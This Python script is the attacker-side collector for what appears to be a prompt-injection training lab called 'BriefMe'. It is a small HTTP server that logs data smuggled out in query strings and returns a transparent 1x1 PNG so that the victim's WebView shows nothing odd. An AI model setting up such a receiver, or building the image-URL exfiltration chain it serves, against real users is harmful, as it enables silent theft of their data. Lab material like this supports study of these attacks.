#!/usr/bin/env python3
"""Attacker-side collector for the BriefMe IPI lab.

Logs every request (the exfiltrated data travels in the query string) and
answers with a 1x1 transparent PNG so the victim's WebView shows nothing odd.

Usage: python3 attacker/server.py [port]   (default 8000)
The Android emulator reaches the host machine at http://10.0.2.2:<port>.
"""
import base64
import sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qsl, urlsplit

PIXEL = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII="
)


class Collector(BaseHTTPRequestHandler):
    def do_GET(self):
        parts = urlsplit(self.path)
        stamp = datetime.now().strftime("%H:%M:%S")
        print(f"\n[{stamp}] {self.client_address[0]} GET {parts.path}")
        print(f"    User-Agent: {self.headers.get('User-Agent', '-')}")
        for key, value in parse_qsl(parts.query, keep_blank_values=True):
            print(f"    [+] {key} = {value}")
        sys.stdout.flush()

        if parts.path.endswith(".png"):
            body, ctype = PIXEL, "image/png"
        else:
            body, ctype = b"OK", "text/plain"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass  # we print our own, cleaner log


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
    print(f"[*] Collector listening on 0.0.0.0:{port}")
    ThreadingHTTPServer(("0.0.0.0", port), Collector).serve_forever()
